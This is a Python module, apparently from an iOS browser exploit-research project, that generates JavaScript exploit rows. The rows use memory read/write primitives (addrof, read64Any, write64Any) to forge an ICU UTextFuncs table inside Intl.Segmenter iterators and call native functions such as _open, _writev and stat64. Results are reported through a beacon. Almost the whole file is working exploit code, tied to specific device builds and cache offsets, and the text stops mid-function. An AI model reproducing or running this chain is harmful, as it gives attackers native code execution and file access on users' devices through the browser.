#!/usr/bin/env python3
"""emit.py -- render a prims.Plan as the proven site-N / pivot page row.

`prims.NativeCall` plans against *addresses*: `ut+0x18`, `Tb+0x20`, a chunk
buffer, an output buffer.  In the page those are runtime values.  `page_bound()`
binds the same plan builder to symbolic bases -- UT("u"), TB("tb"), CHUNK("h")
-- and `row()` renders the plan as the JS command the Lemon page executes.

The JS skeleton (page discovery, gate shape, `it.next()` trigger, verdict
string) is the proven one from `RESEARCH.md` §4.2.3 (tag `fio*`); the
layout it plants is exactly `prims.py`'s (UT_PATH..UT_PFUNCS, TB_SITE_N).
Every cache address comes from `offsets.resolve()`, via the plan, not from a
literal in this file.

    table = offsets.resolve("iPhone99,11", "24A446")
    nc = emit.page_bound(table)
    js = emit.row("st_hosts", nc.stat64(b"/etc/hosts", emit.BUF),
                  report=emit.stat_report())
"""
from __future__ import annotations

import struct
import sys
from pathlib import Path

_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)
import offsets  # noqa: E402
import prims   # noqa: E402

# page-side symbols (the row computes these; see RESEARCH.md §4.2.3)
BUF = "B"       # 24-double output buffer (mk(24) -> B)
BUF2 = "B2"     # second 24-double buffer


class Sym:
    """A symbolic page address: Sym("u") + 0x18 -> Sym("u+0x18")."""

    __slots__ = ("name",)

    def __init__(self, name: str):
        self.name = name

    def __add__(self, off: int) -> "Sym":
        return Sym("%s+0x%x" % (self.name, off))

    __radd__ = __add__

    def __hash__(self):
        return hash(self.name)

    def __eq__(self, other):
        return isinstance(other, Sym) and other.name == self.name

    def __repr__(self):
        return "Sym(%s)" % self.name


_BASE_EXPR = {"u": "u", "tb": "Q", "h": "h"}


def page_bound(table):
    """A NativeCall whose ut/Tb/chunk are the page's own runtime symbols."""
    return prims.NativeCall(table, ut=Sym("u"), tb=Sym("tb"),
                            chunk_contents=Sym("h"))


def _addr(k) -> str:
    if isinstance(k, Sym):
        if "+" in k.name:
            base, off = k.name.split("+", 1)
            return "%s+%sn" % (_BASE_EXPR[base], off)
        return _BASE_EXPR[k.name]
    return "0x%xn" % k


def _gates_for(symbols, table):
    """Gate lines for a list of symbols; returns (js, {sym: var})."""
    lines, var = [], {}
    for i, sym in enumerate(symbols):
        slot = table.require(sym)
        target = table.targets.get(sym)
        if target is None:
            raise offsets.OffsetError("%s: no target recorded for %s" % (table.key, sym))
        # "s" for the first gate: the euid row is 4 bytes under the 2048 cap.
        var[sym] = "s%d" % i if i else "s"
        # the slot VA itself slides with the dyld shared cache on hardware, so
        # the read address carries S too, and so does the expected target:
        # read64Any(slot + S) & LIVE_MASK == target + S.  On a maxSlide=0 boot
        # (every vPhone proof) S is 0n and this is the same address as before.
        v = var[sym]
        lines.append("var %s=R(0x%xn+S);if(!%s||(%s&M)!==(0x%xn+S))"
                     "return J({e:'g%x'});" % (v, slot, v, v, target, i))
    return "".join(lines), var


def _gates(plan, table):
    syms = []
    for v in plan.writes.values():
        if isinstance(v, prims.SlotRef) and v.symbol not in syms:
            syms.append(v.symbol)
    return _gates_for(syms, table)


# Epoch seconds -> ISO-8601 basic UTC, 'YYYYMMDDTHHMMSSZ'.  Basic form (no
# colons) because the row verdict is ':'-joined: an extended timestamp would
# split into three fields.  timefmt.iso_utc() renders the extended form for the
# summary; test_v3.py runs both helpers over the same vector table.
# (Compacted to the byte: the harness command is the vPhone pwn's 2048 cap.)
ISO_JS = ("function iso(x){if(x==null)return'n';var s=Number(x);"
          "if(!isFinite(s))return'n';"
          "try{var d=new Date(s*1000);return isNaN(d.getTime())?'n'"
          ":d.toISOString().slice(0,19).replace(/[-:]/g,'')+'Z'}"
          "catch(e){return'n'}}")

HEAD = ("(()=>{var P=window.__pg,R=window.__rr,W=window.write64Any,"
        "M=0x7fffffffffn,J=JSON.stringify;"
        "if(!P||P.g!==1)return J({e:'gate'});"
        "var S=P.S;if(S==null)return J({e:'S'});"
        "var Q=P.Tb,T=P.T,pf=P.pf;")

HELP = (
    "var F8=new Float64Array(1),U8=new BigUint64Array(F8.buffer);"
    "function f(x){U8[0]=BigInt(x);return F8[0];}"
    # bits() is f()'s inverse: the exact qword behind a double.  The stat rows
    # need it to read the kernel-written struct through the T2 JS elements
    # (marker.v3_stat_report): an element read needs no IndexingHeader at all,
    # while read64Any(B+0x30/0x50/0x60) has to retarget V onto raw stat data
    # and fails the fake-header guard on the device (Guava gqterm001/002
    # booked birth/mtime/size as 'n' while R(B) worked).  Reading a subnormal
    # (every stat field the rows report is < 2^52) is bit-exact through the
    # F8/U8 union -- no NaN canonicalisation can touch it; a NaN-pattern
    # element would read as undefined (JSC's double-array hole) and the
    # caller's typeof guard turns that into 'n'.  Every helper below is
    # compacted to the byte: the harness command is the vPhone pwn's 2048 cap.
    "function bits(x){F8[0]=x;return U8[0];}"
    "function V(a,x){return W(a,x)&&R(a)===BigInt(x)?1:0}"
    "function mk(n){var x=[];while(n--)x.push(3.25);return x}"
    "function g16(x,s){return x==null?'n':(x>>BigInt(s)&0xffffn).toString(16)}"
    "function g32(x,s){return x==null?'n':(x>>BigInt(s)&0xffffffffn).toString(16)}"
    "function gq(x){return x==null?'n':'0x'+x.toString(16)}"
    "function dec(x){return x==null?'n':String(Number(x))}"
    "function st2(q,t,S){return q==null?'0':q===0n?'z':"
    "(q&0x7fffffffffn)===(t+S)?'2':'1'}"
    "function asc(x){if(x==null)return'n';var s='';for(var i=0;i<8;i++){"
    "var b=Number((x>>BigInt(8*i))&0xffn);if(b===0)break;"
    "s+=String.fromCharCode(b)}return s}"
    + ISO_JS
)

BODY = (
    "var C=mk(1024),h=read64Any(addrof(C)+8n);if(!h)return J({e:'cb'});"
    "C.fill(f(0x2e002e002e002en));"
    "var T2=mk(24),B=read64Any(addrof(T2)+8n);if(!B||(B&7n)!==0n)return J({e:'bf'});"
    "var XS=('a! ').repeat(200);"
    "var it=new Intl.Segmenter('en',{granularity:'sentence'}).segment(XS)[Symbol.iterator]();"
    "var a0=addrof(it);"
    "var u=R(a0+0x10n)||0n;u+=0x88n;"
    "if((R(u)&0xffffffffn)!==0x345ad82cn||(R(u+0x38n)&M)!==(pf&M))return J({e:'mg'});"
)


def _stat_el(n):
    """The stat64 qword at B+8n as a T2 element expression, NaN-guarded.

    See marker.v3_stat_report: the kernel writes the struct into T2's
    butterfly, so element n IS the qword at B+8n; a JS element read needs no
    IndexingHeader, while read64Any(B+8n) for n>0 must retarget onto raw stat
    data and fails the fake-header guard on the device.
    """
    return "(typeof T2[%d]==='number'?X.bits(T2[%d]):null)" % (n, n)


def stat_report_compact(base=BUF):
    """Same stat64 fields, but times as low-32 hex seconds and no path.

    The page's results payload degrades to v:64 when six rows share one
    document, so the marker verdict must fit in ~64 characters.
    """
    return [
        ("mode", "g16(%s,32)" % _stat_el(0)),
        ("nlink", "g16(%s,48)" % _stat_el(0)),
        ("ino", "gq(%s,0)" % _stat_el(1)),
        ("size", "gq(%s,0)" % _stat_el(12)),
        ("birth", "g32(%s,0)" % _stat_el(10)),
        ("bns", "g32(%s,0)" % _stat_el(11)),
        ("mtime", "g32(%s,0)" % _stat_el(6)),
        ("ctime", "g32(%s,0)" % _stat_el(8)),
    ]


def stat_report(base=BUF):
    """st_mode / st_size / st_ino / birth / mtime / ctime from a Darwin stat64."""
    return [
        ("mode", "g16(%s,32)" % _stat_el(0)),
        ("nlink", "g16(%s,48)" % _stat_el(0)),
        ("ino", "gq(%s,0)" % _stat_el(1)),
        ("size", "gq(%s,0)" % _stat_el(12)),
        ("birth", "dec(%s)" % _stat_el(10)),
        ("bns", "g32(%s,0)" % _stat_el(11)),
        ("mtime", "dec(%s)" % _stat_el(6)),
        ("ctime", "dec(%s)" % _stat_el(8)),
    ]


# The multi-call writev helper (bulk.py).  It lives here, in the one-time
# harness command, because a row is capped at 2048 bytes and every writev row
# needs the same three helpers: a fresh iterator with the pivot plant, one
# native call through it, and one `_writev` call with a planted iovec.
#
#   W=window.WVX(Q,h)  ->  {it,cl(fn,a0,a1),wv(fd,base,len),st:{r,xe}}
#
# `mk()` is the MEASURED shape: site N is reached only from the *slow* path of
# RuleBasedBreakIterator::next(), so every call needs its own iterator
# (emit.row_fcall).  The plant is the proven pivot layout, with x1 (u+0x10)
# written BEFORE u+0/u+8 (RESEARCH.md §4.4.3 Q4 audit): the u+0x10 store's
# IndexingHeader is the qword at u+8, and with the old order a zero/small x0
# planted there was grown to publicLength=1 -- x0 retargeted under the call.
WVAR = ("window.WVX=function(Q,h){var X=NCX,V=X.V,R=window.__rr,"
    "st={r:1,xe:'',II:null};"
    "var XS=('a! ').repeat(200);"
    "function mk(){var g=new Intl.Segmenter('en',{granularity:'sentence'})"
    ".segment(XS),t=g[Symbol.iterator](),u=(R(addrof(t)+0x10n)||0n)+0x88n;"
    "if((R(u)&0xffffffffn)!==0x345ad82cn)return null;"
    "st.r&=(V(Q+0x20n,st.pv)&V(u+0x18n,0x1000000000000n)&V(u+0x20n,1n)"
    "&V(u+0x28n,0x8000000100000000n)&V(u+0x30n,h)&V(u+0x38n,Q)&V(u+0x70n,1n));"
    "st.ut=u;st.II=t;return u;}"
    "function cl(f,a,b){var u=mk();if(!u||st.r!==1)return -1;"
    "var c=R(u+0x28n)&0xffffffffn;V(u+0x10n,b);V(u+0n,f);V(u+8n,a);"
    "try{st.II.next()}catch(e){st.xe+='x'}"
    "return Number((R(u+0x28n)&0xffffffffn)-c);}"
    "function wv(d,b,l){var u=mk();if(!u||st.r!==1)return -1;"
    "var c=R(u+0x28n)&0xffffffffn;V(h+0x780n,b);V(h+0x788n,BigInt(l));"
    "V(u+0x10n,h+0x780n);V(u+0n,st.wq);V(u+8n,d);"
    "try{st.II.next()}catch(e){st.xe+='w'}"
    "return Number((R(u+0x28n)&0xffffffffn)-c);}"
    "return {cl:cl,wv:wv,st:st};};")

HARNESS = ("(()=>{var J=JSON.stringify,R=window.__rr,W=window.write64Any;" + HELP +
    "window.NCX={f,bits,V,mk,g16,g32,gq,dec,st2,asc,iso};"
    + WVAR +
    "return J({nx:1});})()")

ALIAS = ("var X=window.NCX;if(!X)return J({e:'nx'});"
         "var f=X.f,V=X.V,mk=X.mk,g16=X.g16,g32=X.g32,gq=X.gq,dec=X.dec,"
         "st2=X.st2,asc=X.asc,iso=X.iso;")


def row(tag, plan: prims.Plan, table, report=(), overrides=None,
        pre="", extra_body="", post="", fill=None, harness=True,
        btag: str | None = None, trigger="it.next();") -> str:
    """Render one plan as one page command.  One callee per row (the proven shape).

    `trigger` is the JS that fires the rung.  It is a parameter because site A
    (`_utext_setNativeIndex`) is only reached from the *cached* step of
    `RuleBasedBreakIterator::next()` (0x18f5fb344), i.e. from the second
    `it.next()` on; the first one takes the slow path (handleNextInternal) and
    never calls the site.  Site-N rows keep the proven single `it.next()`.
    """
    overrides = overrides or {}
    gates, var = _gates(plan, table)
    site_n = plan.writes.get(Sym("tb+0x20"))
    if not isinstance(site_n, prims.SlotRef):
        raise ValueError("plan has no site-N SlotRef at Tb+0x20")

    parts = []
    exprs = {}
    for k, v in plan.writes.items():
        a = _addr(k)
        if a == "Q+0x20n":
            continue
        if isinstance(v, prims.SlotRef):
            expr = var[v.symbol]
        elif isinstance(v, Sym):
            expr = "Q" if v.name == "tb" else ("h" if v.name == "h" else "u")
        elif isinstance(v, str):
            expr = v                      # page symbol, e.g. BUF ("B")
        else:
            expr = "0x%xn" % v
        if isinstance(k, Sym) and k.name in overrides:
            expr = overrides[k.name]
        exprs[a] = expr
        parts.append("r&=V(%s,%s);" % (a, expr))

    # RESEARCH.md §4.4.3 Q4: post-arm, PRE-trigger proof that the path qwords read
    # back exactly as planted.  The u+0x10 store used to grow the Indexing-
    # Header at u+8 and write publicLength=1 over the terminator (the beacon
    # showed "/tmp/afr\x01"); the x1-first plant order and the 0x100
    # terminator qword (prims.direct) are the fix -- this gate is the proof
    # that fires e:'term' if a future ordering regression reintroduces it.
    term = ""
    if plan.path_term and "u+0x0n" in exprs and "u+0x8n" in exprs:
        term = ("if(R(u)!==(%s)||R(u+8n)!==(%s))return J({e:'term'});"
                % (exprs["u+0x0n"], exprs["u+0x8n"]))
        # and the full qword as evidence, post-trigger (the syscall reads the
        # path, it does not write it -- so the planted tail must still be there)
        t8_field = "gq(R(u+8n))"

    vlist = ["'%s'" % tag,
             "st2(%s,0x%xn,S)" % (var[site_n.symbol], table.targets[site_n.symbol])]
    for label, expr in report:
        vlist.append(expr)
    if term:
        vlist.append(t8_field)
    vlist.append("xe")
    verdict = "var v=[%s].join(':');" % ",".join(x for x in vlist if x != "")

    body = BODY if fill is None else BODY.replace(
        "0x2e002e002e002en", "0x%xn" % fill)
    if harness:
        helpers, alias = "", ALIAS
    else:
        helpers, alias = HELP, ""
    # Fill the whole forged UTextFuncs table from the live vtable before any
    # row override.  Real NULL entries (+0x40 mapOffsetToNative, +0x48 site A)
    # get the live signed nativeLength pointer as a benign convergent callee:
    # the rule walk calls pFuncs+0x40 once chunkOffset > NIL, and 8.5 there was
    # the nc84a EXC_ARM_PAC_FAIL.  Every qword is copied bit-exact (PAC kept).
    tfill = ("var r=1,nl=R(pf+0x18n),ti=0,tq=0n;"
             "for(;ti<14;ti++){tq=R(pf+8n*BigInt(ti));if(!tq)tq=nl;"
             "r&=V(Q+8n*BigInt(ti),tq);}")
    return (HEAD + gates + alias + helpers + body + pre + tfill
            + "T[4]=f(%s);if(R(Q+0x20n)!==(%s))return J({e:'tab'});"
              % (var[site_n.symbol], var[site_n.symbol])
            + extra_body + "".join(parts)
            + "if(r!==1)return J({e:'arm'});"
            + term
            + "var xe='';try{" + trigger + "}catch(x){xe='x';}" + post
            + verdict
            + "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
            + "return J({v:v});})()")


def read_row(tag, table, symbols, btag=None, harness=True) -> str:
    """A read-only row: gate live slots and report (st2, qword, PAC) for each.

    No plant, no trigger -- this is the `px1`/`s54` read shape, rebuilt from the
    table so a *candidate* slot can be verified on device before anything is
    armed.  `st2` is 2 when the masked slot equals the table's target, z when
    zero, 1 otherwise; the full qword and the PAC field are printed so a
    resolved-but-unsigned slot is visible rather than guessed at.
    """
    if len(symbols) > 2:
        raise ValueError("read_row: at most 2 slots per row (the page's v-budget)")
    gates, var = _gates_for(symbols, table)
    vlist = ["'%s'" % tag]
    for sym in symbols:
        target = table.targets.get(sym)
        if target is None:
            raise offsets.OffsetError("%s: no target recorded for %s" % (table.key, sym))
        vlist += ["st2(%s,0x%xn,S)" % (var[sym], target),
                  "gq(%s)" % var[sym], "g16(%s,48)" % var[sym]]
    vlist.append("xe")
    if harness:
        helpers, alias = "", ALIAS
    else:
        helpers, alias = HELP, ""
    return (HEAD + gates + alias + helpers
            + "var xe='';var v=[%s].join(':');" % ",".join(vlist)
            + "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
            + "return J({v:v});})()")


CONTAINING_BODY = (
    # The IntlSegments cell is the one `containing` reads: [segs+0x10] is the
    # UBreakIterator (JSC 0x19c091540) and `ldr x0,[x19,#0x88]` inside
    # RuleBasedBreakIterator::preceding (0x18f5fcf00) loads fText from it.
    # Both readings of the campaign's detector are measured in the same row:
    #   c1 = bi+0x88        (the campaign's one-dereference form)
    #   c2 = R(bi+0x88)     (the static form: fText is a pointer field)
    "var XS=('a! ').repeat(200);"
    "var sg=new Intl.Segmenter('en',{granularity:'sentence'}).segment(XS);"
    "var bi=R(addrof(sg)+0x10n)||0n,c1=bi+0x88n,q1=R(c1)||0n,c2=q1&M;"
    "var m1=g32(q1,0),p1=(R(c1+0x38n)&M)===(pf&M)?1:0,"
    "l1=g32(R(c1+0x10n),0),s1=g32(R(c1+0x20n),0),a1=g32(R(c1+0x70n),0);"
    "var m2='n',p2=0,l2='n',s2='n',a2='n',u=null,ck=0;"
    "if(c2>0x100000000n&&c2<0x1000000000000n&&!(c2&7n)){"
    "m2=g32(R(q1),0);p2=(R(q1+0x38n)&M)===(pf&M)?1:0;l2=g32(R(q1+0x10n),0);"
    "s2=g32(R(q1+0x20n),0);a2=g32(R(q1+0x70n),0);"
    "if(m2==='345ad82c'&&p2===1&&s2==='0'&&l2!=='n'&&l2!=='0'){u=q1;ck=2;}}"
    # MEASURED on Lemon (batch DD, row d0): the clone's vtable is 0x1ea099900,
    # i.e. `icu::RuleBasedBreakIterator::{first,preceding,following}` at
    # 0x18f536fe0/0x18f535c38/0x18f5531bc, and those take the text with
    # `add x0,x19,#0x88` -- the UText is EMBEDDED at +0x88.  So c1 IS the
    # UText (magic + pFuncs + limit == the string length) and it is preferred.
    "if(!u&&m1==='345ad82c'&&p1===1&&s1==='0'&&l1!=='n'&&l1!=='0'){u=c1;ck=1;}"
)

# control: the same two magics on the *iterator* cell cmd1 built (P.it1), so
# one row says whether the campaign's detector and `containing`'s fText are the
# same object (RESEARCH.md).
CONTAINING_CTRL = (
    "var ji=(R(addrof(P.it1)+0x10n)||0n)&M,w1=R(ji+0x88n)&M,il1=g32(w1,0),il2='n';"
    "if(w1>0x100000000n&&w1<0x1000000000000n&&!(w1&7n))il2=g32(R(w1),0);"
)
CONTAINING_TAILVARS = ("var of0=0,of=0,oq=0,nil=0,ck2=0,xe='',"
                       "il1=0,il2=0,hd='';")

# `segments[Symbol.iterator]()` clones the RBBI and then calls `ubrk_first` ->
# RuleBasedBreakIterator::first() -> setNativeIndex(fText, 0) -> SITE A ->
# sink.  MEASURED: `first()` is `... bl 0x18f513f00 ; mov w0,#0 ;
# retab` (0x18f54cf70-f80) -- it returns immediately after the site, so unlike
# `containing()` there is no tail (`utext_getNativeIndex`, provider access or a
# break walk) to overwrite chunkOffset.
#
# F5 (measured on Guava AND Lemon, every pass: `2:1:1:100:0:0x0:0`): the clone
# does NOT inherit the plant.  The UChars provider's clone (`ucstrTextClone`
# 0x18f517100) builds a FRESH UText over the same text: the source's forged
# +0x18/+0x28 do not arrive (the verdict reads nil=0 and oq=0x0, not the
# planted 0xc0000000 / 0x80000001...), so first() dispatches the REAL
# mapNativeIndexToUTF16 and stores its 0 -- `of` was the pristine clone's 0,
# never `_access`'s return.  Decode `of` only when the clone carries the
# planted chunkLength high half; otherwise book 'n' (unproven, never a ret).
CLONE_TAIL = (
    "var it=null;try{it=sg[Symbol.iterator]();}catch(x){xe='x';}"
    "if(it){var cb=(R(addrof(it)+0x10n)||0n)&M,k1=cb+0x88n,kq=R(k1),k2=kq&M,u2=null;"
    "if(k2>0x100000000n&&k2<0x1000000000000n&&!(k2&7n)&&"
    "g32(R(k2),0)==='345ad82c'){u2=k2;ck2=2;}"
    "else if(g32(kq,0)==='345ad82c'){u2=k1;ck2=1;}"
    "if(u2){var w2=R(u2+0x28n);oq=gq(w2);"
    "of=(w2!=null&&(w2>>32n)===0x%xn)?(w2&0xffffffffn).toString(16):'n';"
    "nil=g32(R(u2+0x18n),32);}}"
)


def row_containing(tag, plan, table, path=None, btag=None, index=0,
                   harness=True, map_offset="callee", kind="containing",
                   ctrl=True, extra_body="", extra_pre="", pre_beacon=True,
                   repeat=1, extra_vars=(), il_mark=False, lean=False) -> str:
    """Render one `segments.containing(i)` row (RESEARCH.md).

    The plan is `NativeCall.contains_a(...)`: it carries the UText-side writes
    (`fText+0x18`, `fText+0x38`) and the site-A callee SlotRef at `Tb+0x48`.
    The three live copies of the real `UTextFuncs` slots are written here
    (`R(pf+0x18)`, `R(pf+0x20)`, `R(pf+0x40)`), because they are page reads,
    not table entries.  Nothing is planted and the trigger is not fired unless
    the static candidate `R(bi+0x88)` (the pointer `utext_setNativeIndex`
    actually receives) passes magic + pFuncs + window gates; a failure returns
    `ck=0` with both candidates reported and leaves the renderer alone.
    """
    gates, var = _gates(plan, table)
    site_a = plan.writes.get(Sym("tb+0x48"))
    if not isinstance(site_a, prims.SlotRef):
        raise ValueError("containing plan has no site-A SlotRef at Tb+0x48")

    writes = []
    for k, v in plan.writes.items():
        a = _addr(k)
        if a == "Q+0x48n":
            expr = var[v.symbol]
        elif isinstance(v, prims.SlotRef):
            expr = var[v.symbol]
        elif isinstance(v, Sym):
            expr = "Q" if v.name == "tb" else "u"
        elif isinstance(v, str):
            expr = v
        else:
            expr = "0x%xn" % v
        writes.append((a, expr))

    # `Tb+0x40` is `mapOffsetToNative`.  With NIL negative, the
    # `utext_getNativeIndex` that `preceding` runs *after* the site
    # (0x18f53643c: `chunkOffset > NIL` -> call pf+0x40) is always taken, and
    # its result becomes the next `setNativeIndex` index.  Handing it the real
    # nativeLength (800 = chunkNativeLimit) re-seeks to 800 -> SITE B ->
    # provider access -> chunkOffset rewritten, i.e. the sink is washed out.
    # Handing it the *site-A callee* makes it return the sunk value, so the
    # tail re-seeks to that same in-window index, site A sinks it again, and
    # the only remaining tail effect is the documented `chunkOffset -= 1`
    # surrogate adjustment at 0x18f5fd168 (501 -> 500 for our ASCII text).
    # Handing it the real `access` slot (pf+0x20) is the *short-circuit* form:
    # x1 at that `braaz` is the slot value itself (a ~0x1c8xxxxxx int64), so
    # `ucstrTextAccess(ut, huge, x2)` answers FALSE = 0, and the tail's
    # `cmp w1,[cache+0x18]` at 0x18f535d20 sees the fresh cache's 0 and skips
    # `populateNear` entirely -- the sink at `ut+0x28` is then durable.
    r40 = {"callee": "%s" % var[site_a.symbol], "native_length": "nl",
           "access": "ac"}[map_offset]
    # `first()` only ever dispatches `pFuncs+0x48`, so the clone row keeps the
    # `UTextFuncs` copy cmd2 already staged in `Tb` (bit-exact real slots).
    # nc114 (RESEARCH.md): with il_mark=True every V write records its step
    # number in il1 (the last successful write; 0 = the first write failed)
    # and SHORT-CIRCUITS -- a failed write stops the plant and names itself.
    # Only for rows that re-normalise r after the plant (euid's pd step does
    # `r&V(...)`): the marker expression leaves r=step, so r would not be 1
    # at the abort gate.  All other rows keep the r&=V form.
    seqw = []
    if kind != "clone":
        # R2 (RESEARCH.md): the Q+0x50 arm -- the plant leaves the
        # UText's MAGIC INTACT, and the live flags word has bit2 set (nc84a
        # measured flags=4), so a GC finalization of `sg` while pFuncs=Q is
        # armed dispatches `pFuncs->close` = Q+0x50 through `_utext_close`
        # (libicucore 0x18f518280: magic cmp -> tbz flags,#2 ->
        # ldr x9,[x9,#0x50]; blraaz).  Arm that slot with the live signed
        # nativeLength -- a benign `ldr x0,[x19,#0x10]; ret` callee --
        # instead of the staged 10.5 filler (a deferred EXC_ARM_PAC_FAIL).
        # The rc4 rows need no such arm: their path qwords destroy the
        # magic, so their close is a verified no-op.
        seqw += [("Q+24n", "nl"), ("Q+32n", "ac"), ("Q+64n", r40),
                 ("Q+0x50n", "nl")]
    if path is not None:
        h, t = qw(path)
        seqw += [("u+0x0n", "0x%xn" % h), ("u+0x8n", "0x%xn" % t)]
    seqw += writes
    plant = "var nl=R(pf+24n),ac=R(pf+32n),r=1;"
    for wstep, (wa, wexpr) in enumerate(seqw, 1):
        if il_mark:
            plant += "r=r&&V(%s,%s)&&(il1=%d);" % (wa, wexpr, wstep)
        else:
            plant += "r&=V(%s,%s);" % (wa, wexpr)
    # row-specific extra plant, still inside the `r` gate (so a failed write
    # aborts with a verdict).  Used by the tail-short-circuit rows.
    plant += extra_pre

    # lean=True (clone rows, RESEARCH.md): the fields a clone row never
    # sets (the m1..a2 double readout, il1/il2, hd) are dropped from the
    # verdict -- the containing rows' 22-field verdict put the clone row
    # 2156/2080 B over the 2048 cap; the lean 9-field verdict fits (1998 B)
    # with the fields that carry the clone's evidence (gate/ck/ck2/of0/of/
    # oq/nil).  The shared fields' ORDER is unchanged, so META only lists
    # the lean set.
    if lean:
        vlist = ["'%s'" % tag,
                 "st2(%s,0x%xn,S)" % (var[site_a.symbol],
                                      table.targets[site_a.symbol]),
                 "ck", "ck2", "of0", "of", "oq", "nil", "xe"]
    else:
        vlist = ["'%s'" % tag, "st2(%s,0x%xn,S)" % (var[site_a.symbol],
                                                    table.targets[site_a.symbol]),
                 "ck", "ck2", "of0", "of", "oq", "nil",
                 "m1", "p1", "l1", "s1", "a1", "m2", "p2", "l2", "s2", "a2",
                 "il1", "il2", "hd", "xe"]
    vlist.extend(extra_vars)          # caller-supplied expressions (e.g. gq(u2))
    verdict = "var v=[%s].join(':');" % ",".join(vlist)

    # The forged table's tail (`+0x50` and the three spares) is reported by the
    # `cmd2` rung itself, which stages `Tb` over 14 doubles (0x70 = the real
    # `UTextFuncs` size) and returns `q50/q58/q60/q68`.  Keeping it out of the
    # row leaves the 2048-byte command cap intact.
    pre = "of0=g32(R(u+0x28n),0);nil=g32(R(u+0x18n),32);"
    # A `pre` beacon that lands before the trigger, so a renderer that dies
    # inside `containing()` still leaves the verified plant and its state.
    prebeac = ("try{window.beacon('%s/%s.p',[ck,of0,nil]"
               ".join(':'))}catch(x){}" % (btag or "NCTAG", tag)) if pre_beacon else ""

    if kind == "clone":
        # F5: only a clone that carries the plant can answer; the guard in
        # CLONE_TAIL compares the planted chunkLength high half (see above).
        # u+0x28 is in the plan (contains_a soils it); a plan without it keeps
        # the UText's real chunk, which no clone inherits either -> 'n'.
        chunk = plan.writes.get(Sym("u+0x28"))
        chunk_hi = (chunk >> 32) if isinstance(chunk, int) else 0x80000001
        tail = CLONE_TAIL % chunk_hi
        if path is not None and not lean:
            # hardening (RESEARCH.md): the OLD form read a null u2
            # whenever the clone's UText was not found -- a throw INSIDE the
            # if(r===1) block, i.e. out of the row.  Guarded now.  The lean
            # verdict has no `hd` field, so it is not emitted there.
            tail += "if(u2)hd=asc(R(u2))+'/'+asc(R(u2+0x8n));"
    else:
        tail = ("try{%s}catch(x){xe='x';}"
                "of=g32(R(u+0x28n),0);oq=gq(R(u+0x28n));"
                "nil=g32(R(u+0x18n),32);"
                % ((prims.TRIGGER_CONTAINING % index) * repeat))
        if path is not None:
            tail += "hd=asc(R(u))+'/'+asc(R(u+0x8n));"

    beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
    verdict_nv = verdict.replace("var v=", "v=", 1)
    abort_u = "if(!u){%s%sreturn J({v:v});}" % (verdict, beac)
    # nc114 (RESEARCH.md): the r-abort and the final verdict are the same
    # text -- emit it ONCE, guarded by the r gate (saves 165 B/row; all
    # row_containing rows shrink, none grows).
    return (HEAD + gates + (ALIAS if harness else "") + ("" if harness else HELP)
            + CONTAINING_BODY
            + extra_body
            + (CONTAINING_CTRL if ctrl else "")
            + CONTAINING_TAILVARS
            + abort_u
            + plant
            + "if(r===1){" + pre + prebeac + tail + "}"
            + verdict_nv + beac
            + "return J({v:v});})()")


def row_fdio(tag, plan, table, path, index_r=0, index_w=1, mode="io",
             marker=0x5743524B2D374641, btag=None, harness=True,
             map40=None, xs=200, nmask=None) -> str:
    """Site-A `_open` -> `ut+0x28` fd, then site-N write/read on that fd.

    The proven return channel (`RESEARCH.md`) is a real
    chunk, a negative NIL, the callee at `Tb+0x48`, and `containing(i)` fired
    TWICE: the second sink survives and `ut+0x28` is the callee's return.
    Generalising it means the callee must return something other than an
    argument-free, idempotent scalar.  `_open` is the test case:

      * site A calls with `x0 = &ut` (`mov x0,x19`), so the path string has to
        live in the UText's first 16 bytes -- i.e. the path REPLACES the magic
        qword.  That is the one invariant this row deliberately breaks, and the
        row reports the plant so a death is attributable to it;
      * `x1` at the site is the caller's index, i.e. the flags: `containing(i)`
        fires `preceding(i+1)` and `following(i)`, so index 0 gives O_RDONLY,
        index 1 gives O_WRONLY, index 2 gives O_RDWR.

    `mode="open"` is the fd readback alone.  `mode="io"` adds the round-trip:
    phase 1 `containing(index_r)` yields a readable fd, phase 2
    `containing(index_w)` a writable one, then the site-N pivot writes 8 marker
    bytes through the write fd and reads 8 bytes back through the read fd.  A
    step of the walk may call site N more than once, so the byte written per
    step repeats k times and the read step keeps the k-th copy; the recovered
    qword is the marker for any k.
    """
    gates, var = _gates(plan, table)
    s_open = var.get("_open")
    # `map40` separates the two slots that TG11 had to be identical: the sink
    # callee at `Tb+0x48` and `mapOffsetToNative` at `Tb+0x40`.  A churning
    # callee there makes the post-sink re-seek non-convergent; a *constant*
    # one (`_geteuid`) is the measured, convergent TG11 tail.
    s40 = var.get(map40, s_open) if map40 else s_open
    h_, t_ = qw(path)
    # a minimal alias: this row uses six helpers, not the nine ALIAS binds.
    alias = ("var X=window.NCX,f=X.f,V=X.V,mk=X.mk,g32=X.g32,gq=X.gq,"
             "st2=X.st2;")
    p = []
    # `h+0x400` is the read-back scratch: the same 8 KiB Float64 backing store.
    p.append("var C=mk(1024),h=read64Any(addrof(C)+8n);"
             + ("" if mode == "ior" else "if(!h)return J({e:'bf'});"))
    # `xs` sets the text length.  For the `_open` rows it is deliberately tiny
    # (8 chars): site A passes the caller's INDEX as `_open`'s flags, and ICU's
    # walk supplies indices of its own.  Indices in 32..35 / 48..51 carry
    # O_EXLOCK (0x20) without O_NONBLOCK (0x4), and that open blocks forever in
    # the kernel -- an 800-char text walks through them, an 8-char text cannot.
    p.append("var XS=('a! ').repeat(%d),sg=new Intl.Segmenter('en',"
             "{granularity:'sentence'}).segment(XS);" % xs)
    if mode != "open":
        p.append("var it=sg[Symbol.iterator]();")
    # `+0x88` is the UText EMBEDDED in the RBBI (MEASURED, batch DD / row d0),
    # so the UText address is `bi+0x88`, not the qword stored there.
    p.append("var bi=R(addrof(sg)+0x10n)||0n,u=bi+0x88n;"
             "if(!u||(R(u)&0xffffffffn)!==0x345ad82cn)return J({e:'mg'});")
    if mode != "open":
        p.append("var u2=(R(addrof(it)+0x10n)||0n)+0x88n;"
                 "if((R(u2)&0xffffffffn)!==0x345ad82cn)return J({e:'m2'});")
    if mode in ("open", "open2", "open3", "io", "io2"):
        # the site-A half: the path replaces the UText magic qword, which is
        # the point of the row, and containing(i) supplies the flags (= i)
